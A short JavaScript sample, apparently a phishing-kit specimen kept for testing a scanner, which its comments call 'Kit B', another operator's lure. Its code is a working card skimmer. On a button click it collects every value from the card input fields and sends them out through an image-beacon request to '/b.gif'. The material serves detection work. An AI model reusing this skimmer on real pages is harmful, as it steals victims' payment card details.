// Kit B: a different operator's lure. Collects card details in one step and
// "submits" through an image beacon, which the scanner never lets out.
window.onload = function () {
  var button = document.querySelector('#claim');
  button.onclick = function () {
    var data = [].map.call(document.querySelectorAll('.card-box input'), function (i) { return i.value; });
    new Image().src = '/b.gif?d=' + encodeURIComponent(data.join('|'));
  };
};
